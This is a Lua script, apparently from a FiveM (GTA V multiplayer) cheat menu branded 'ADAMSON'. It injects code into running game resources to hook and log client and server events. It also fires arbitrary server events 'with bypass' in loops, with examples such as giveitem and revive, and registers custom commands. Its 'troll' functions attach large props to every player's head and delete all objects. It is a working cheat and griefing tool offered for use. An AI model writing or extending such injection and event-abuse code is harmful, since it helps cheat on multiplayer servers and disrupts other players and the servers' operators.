    for _, playerId in ipairs(GetActivePlayers()) do
        local playerName = GetPlayerName(playerId)
        if playerName and string.find(string.lower(playerName), searchQuery) then
            local ped = GetPlayerPed(playerId)
            local targetCoords = GetEntityCoords(ped)
            local distance = #(playerCoords - targetCoords)
            local serverId = GetPlayerServerId(playerId)
            local info = string.format("^0ID: %d | ^4Name: %s ^6Distance: (%.1fm)", serverId, playerName, distance)
            print("[^3ADAMSON^0] " .. info)
            found = true
        end
        Wait(100)
    end

    if found then 
        TriggerEvent(Notification_Event, {type = 'inform', msg = 'Press [F8] to see the results'}) 
    else 
        print("[^3ADAMSON^0] ^1No players found with that name.") 
        TriggerEvent(Notification_Event, {type = 'error', msg = 'No players found with that name.'}) 
    end
end)

Server_Event_Input = MachoMenuInputbox(Tab5Group1, "Resource Name", "Example: es_extended")
MachoMenuButton(Tab4Group1, "Client Event Debugger", function()
    local LocatedText = MachoMenuGetInputbox(Server_Event_Input)
    local Client_Event_Function = [[
        print('[^3ADAMSON^0] Manually logged resource')
        local Original_Event = TriggerEvent
        local function SerializeTable(tbl)
            local str = "{ "
            for k, v in pairs(tbl) do
                local keyStr = tostring(k)
                local valType = type(v)
                local valStr
                if valType == "string" then valStr = '"' .. v .. '"'
                elseif valType == "table" then valStr = SerializeTable(v)
                else valStr = tostring(v) end
                str = str .. keyStr .. " = " .. valStr .. ", "
            end
            if str:sub(-2) == ", " then str = str:sub(1, -3) end
            return str .. " }"
        end

        function Logger_Bypass(eventName, ...)
            local args = {...}
            local argString = ""
            for i, v in ipairs(args) do
                local argType = type(v)
                if argType == "string" then argString = argString .. '"' .. v .. '", '
                elseif argType == "table" then argString = argString .. SerializeTable(v) .. ", "
                else argString = argString .. tostring(v) .. ", " end
            end

            if #argString > 0 then
                argString = argString:sub(1, -3)
                print('[^3ADAMSON^0] TriggerEvent("' .. eventName .. '", ' .. argString .. ')')
            else
                print('[^3ADAMSON^0] TriggerEvent("' .. eventName .. '")')
            end
        end

        function TriggerEvent(eventName, ...)
            Logger_Bypass(eventName, ...)
            Original_Event(eventName, ...)
        end
    ]]

    MachoInjectResource(LocatedText, Client_Event_Function)
end)

MachoMenuButton(Tab5Group1, "Server Event Debugger", function()
    local LocatedText = MachoMenuGetInputbox(Server_Event_Input)
    local Server_Event_Function = [[
        print('[^3Vxr^0] Manually logged resource')
        local Original_Event = TriggerServerEvent
        local function SerializeTable(tbl)
            local str = "{ "
            for k, v in pairs(tbl) do
                local keyStr = tostring(k)
                local valType = type(v)
                local valStr
                if valType == "string" then valStr = '"' .. v .. '"'
                elseif valType == "table" then valStr = SerializeTable(v)
                else valStr = tostring(v) end
                str = str .. keyStr .. " = " .. valStr .. ", "
            end
            if str:sub(-2) == ", " then str = str:sub(1, -3) end
            return str .. " }"
        end

        function Logger_Bypass(eventName, ...)
            local args = {...}
            local argString = ""
            for i, v in ipairs(args) do
                local argType = type(v)
                if argType == "string" then argString = argString .. '"' .. v .. '", '
                elseif argType == "table" then argString = argString .. SerializeTable(v) .. ", "
                else argString = argString .. tostring(v) .. ", " end
            end

            if #argString > 0 then
                argString = argString:sub(1, -3)
                print('[^3ADAMSON^0] TriggerServerEvent("' .. eventName .. '", ' .. argString .. ')')
            else
                print('[^3ADAMSON^0] TriggerServerEvent("' .. eventName .. '")')
            end
        end

        function TriggerServerEvent(eventName, ...)
            Logger_Bypass(eventName, ...)
            Original_Event(eventName, ...)
        end
    ]]

    MachoInjectResource(LocatedText, Server_Event_Function)
end)

Wait(100)


-- Scan All Resources
MachoMenuButton(Tab5Group1, "Scan All Resources", function()
    MachoInjectResource('any', [[
        print("^3[ADAMSON Scan] ===== RESOURCE LIST =====^0")
        for i = 0, GetNumResources() - 1 do
            local resourceName = GetResourceByFindIndex(i)
            local resourceState = GetResourceState(resourceName)
            print("^2[ADAMSON Scan] Resource: " .. resourceName .. " | State: " .. resourceState .. "^0")
        end
        print("^3[ADAMSON Scan] ===== END OF LIST =====^0")
    ]])
    MachoMenuNotification("Scan Resources", "Resource list printed to F8")
end)

Command_Function = MachoMenuInputbox(Tab5Group2, "Custom Command Function", "Example: TriggerServerEvent('giveitem', args[1], args[2])")
Command_Input = MachoMenuInputbox(Tab5Group2, "Custom Command", "Example: manto (Usage: /manto 'money' 1000)")
MachoMenuButton(Tab5Group2, "Register Custom Command", function()
    local Input_Command = MachoMenuGetInputbox(Command_Input)
    local Input_Command_Function = MachoMenuGetInputbox(Command_Function)
    if Input_Command and Input_Command ~= "" then
        local args_list = {}
        for arg in Input_Command_Function:gmatch("args%[%d+%]") do table.insert(args_list, arg) end
        local args_str = ""
        if #args_list > 0 then args_str = " " .. table.concat(args_list, " ") end
        local Command_Functions = [[
            print("[^3Vxr^0] ^2Successfully Registered Command [^0/]] .. Input_Command .. args_str .. [[^2]")
            TriggerEvent(']] .. Notification_Event .. [[', {type = 'inform', msg = "Successfully Registered Command [/]] .. Input_Command .. args_str .. [[]"})
            RegisterCommand(']] .. Input_Command .. [[', function(source, args)
                ]] .. Input_Command_Function .. [[
            end)
        ]]
        MachoInjectResource(resource_selected, Command_Functions)
    else
        print("No command input provided.")
    end
end)

Execute_Event_Input = MachoMenuInputbox(Tab5Group2, "Custom Event", "Example: TriggerServerEvent('esx_ambulance:revive', 1)")
MachoMenuButton(Tab4Group2, "Execute Event With Bypass", function()
    local Input_Event = MachoMenuGetInputbox(Execute_Event_Input)
    if Input_Event and Input_Event ~= "" then
        MachoInjectResource(resource_selected, [[]] ..Input_Event.. [[]])
    else
        print("No event input provided.")
    end
end)

Loop_Active = false
Loop_Seconds = MachoMenuInputbox(Tab5Group2, "Loop Interval (ms)", "Example: 1000 (1 second per loop)")
MachoMenuButton(Tab4Group2, "Execute Event in Loop", function()
    Loop_Active = not Loop_Active
    local Input_Event = MachoMenuGetInputbox(Execute_Event_Input)
    local Input_Seconds = tonumber(MachoMenuGetInputbox(Loop_Seconds)) or 1000
    if Input_Event and Input_Event ~= "" then
        if Loop_Active then
            CreateThread(function()
                while Loop_Active do
                    MachoInjectResource(resource_selected, [[]] ..Input_Event.. [[]])
                    Wait(Input_Seconds)
                end
            end)
        end
    else
        print("No event input provided.")
    end
end)

Count_Control = MachoMenuInputbox(Tab5Group2, "Count Control Repeat Limit", "Example: 5 (This loops from 0 to 5 count)")
MachoMenuButton(Tab4Group2, "Execute Event in Count Control Loop", function()
    local Input_Event = MachoMenuGetInputbox(Execute_Event_Input)
    local Input_Count = tonumber(MachoMenuGetInputbox(Count_Control)) or 5
    local Input_Seconds = tonumber(MachoMenuGetInputbox(Loop_Seconds)) or 1000
    if Input_Event and Input_Event ~= "" then
        CreateThread(function()
            for i = 0, Input_Count do
                MachoInjectResource(resource_selected, [[]] ..Input_Event.. [[]])
                Wait(Input_Seconds)
            end
        end)
    else
        print("No event input provided.")
    end
end)

-- Props Trolls
local PROP_MODELS = {
    small = {
        "prop_fire_hydrant_1",        
        "p_spinning_anus_s",
        "prop_cj_big_boat",
        


    },
    big = {
        "db_apart_09_",
        "prop_windmill_01",
        "db_apart_03_",
        "prop_start_gate_01",

        
    },
}

local HEAD_BONE_INDEX = 12844
local SPAWN_OFFSET = {x = 1.0, y = 1.0, z = 0.0}
local HEAD_ATTACHMENT_OFFSET = {x = 0.0, y = 0.0, z = 0.25}
local VERTICAL_SPACING = 0.15

local loadedModels = {}

local function loadModel(modelName)
    local hash = GetHashKey(modelName)
    
    if loadedModels[hash] then
        return hash
    end
    
    RequestModel(hash)
    local timeout = 0
    while not HasModelLoaded(hash) and timeout < 100 do
        Wait(10)
        timeout = timeout + 1
    end
    
    if HasModelLoaded(hash) then
        loadedModels[hash] = true
        return hash
    end
    
    return nil
end

local function spawnPropsOnHeads(propList, notificationText)
    CreateThread(function()
        local modelHashes = {}
        for _, model in ipairs(propList) do
            local hash = loadModel(model)
            if hash then
                table.insert(modelHashes, hash)
            end
        end
        
        local spawnedCount = 0
        for _, playerId in ipairs(GetActivePlayers()) do
            local ped = GetPlayerPed(playerId)
            if DoesEntityExist(ped) then
                local headBone = GetPedBoneIndex(ped, HEAD_BONE_INDEX)
                
                for i, hash in ipairs(modelHashes) do
                    local prop = CreateObject(hash, 0.0, 0.0, 0.0, true, false)
                    if DoesEntityExist(prop) then
                        local zOffset = HEAD_ATTACHMENT_OFFSET.z + (i * VERTICAL_SPACING)
                        AttachEntityToEntity(
                            prop, ped, headBone,
                            HEAD_ATTACHMENT_OFFSET.x,
                            HEAD_ATTACHMENT_OFFSET.y,
                            zOffset,
                            0.0, 0.0, 0.0,
                            true, true, false, true, 1, true
                        )
                        spawnedCount = spawnedCount + 1
                    end
                end
            end
        end
        
        MachoMenuNotification("Props", notificationText .. " (" .. spawnedCount .. " spawned)")
    end)
end

PropInputHandle = MachoMenuInputbox(Tab6Group1, "Manual Spawn Prop", "prop_barrier_work01a")

MachoMenuButton(Tab6Group1, "Spawn Prop", function()
    local propModel = MachoMenuGetInputbox(PropInputHandle)
    if not propModel or propModel == "" then
        MachoMenuNotification("Props", "Invalid prop model")
        return
    end
    
    local hash = loadModel(propModel)
    if not hash then
        MachoMenuNotification("Props", "Failed to load model: " .. propModel)
        return
    end
    
    local playerPed = PlayerPedId()
    local coords = GetEntityCoords(playerPed)
    local prop = CreateObject(
        hash,
        coords.x + SPAWN_OFFSET.x,
        coords.y + SPAWN_OFFSET.y,
        coords.z + SPAWN_OFFSET.z,
        true, false, false
    )
    
    if DoesEntityExist(prop) then
        MachoMenuNotification("Props", "Spawned: " .. propModel)
    else
        MachoMenuNotification("Props", "Failed to spawn: " .. propModel)
    end
end)

MachoMenuButton(Tab6Group1, "Clear All Props", function()
    MachoInjectResource('any', [[
        local objects = GetGamePool("CObject")
        local deletedCount = 0
        
        for i = 1, #objects do
            local obj = objects[i]
            if DoesEntityExist(obj) then
                DeleteEntity(obj)
                deletedCount = deletedCount + 1
            end
        end
        
        print("^2[ADAMSON CLEAR PROPS] SUCCESS: Deleted " .. deletedCount .. " props^0")
    ]])

    loadedModels = {}
    MachoMenuNotification("Clear Props", "All props cleared")
end)

MachoMenuButton(Tab6Group1, "Spawn All Props (Head)", function()
    local allProps = {}
    for _, prop in ipairs(PROP_MODELS.small) do
        table.insert(allProps, prop)
    end
    for _, prop in ipairs(PROP_MODELS.big) do
        table.insert(allProps, prop)
    end
    
    spawnPropsOnHeads(allProps, "All props spawned on players")
end)

MachoMenuButton(Tab6Group1, "Spawn Big Props (Head)", function()
    spawnPropsOnHeads(PROP_MODELS.big, "Big props spawned on players")
end)

MachoMenuButton(Tab6Group1, "Spawn Small Props (Head)", function()
    spawnPropsOnHeads(PROP_MODELS.small, "Small props spawned on players")
end)

local function spawnPropsOnGround(propList, notificationText)
    CreateThread(function()
        local playerPed = PlayerPedId()
        local playerCoords = GetEntityCoords(playerPed)
        
        local modelHashes = {}
        for _, model in ipairs(propList) do
            local hash = loadModel(model)
            if hash then
                table.insert(modelHashes, hash)
            end
        end
        
        local spawnedCount = 0
        local radius = 3.0
        local angleStep = (2 * math.pi) / #modelHashes
        
        for i, hash in ipairs(modelHashes) do
            local angle = (i - 1) * angleStep
            local spawnX = playerCoords.x + (radius * math.cos(angle))
            local spawnY = playerCoords.y + (radius * math.sin(angle))
            local spawnZ = playerCoords.z
            
            local prop = CreateObject(hash, spawnX, spawnY, spawnZ, true, false, false)
            if DoesEntityExist(prop) then

                PlaceObjectOnGroundProperly(prop)
                spawnedCount = spawnedCount + 1
            end
        end
        
        MachoMenuNotification("Ground Props", notificationText .. " (" .. spawnedCount .. " spawned)")
    end)
end

MachoMenuButton(Tab6Group1, "Spawn All Props (Ground)", function()
    local allProps = {}
    for _, prop in ipairs(PROP_MODELS.small) do
        table.insert(allProps, prop)
    end
    for _, prop in ipairs(PROP_MODELS.big) do
        table.insert(allProps, prop)
    end
    
    spawnPropsOnGround(allProps, "All props spawned on ground")
end)

MachoMenuButton(Tab6Group1, "Spawn Big Props (Ground)", function()
    spawnPropsOnGround(PROP_MODELS.big, "Big props spawned on ground")
end)

MachoMenuButton(Tab6Group1, "Spawn Small Props (Ground)", function()
    spawnPropsOnGround(PROP_MODELS.small, "Small props spawned on ground")
end)
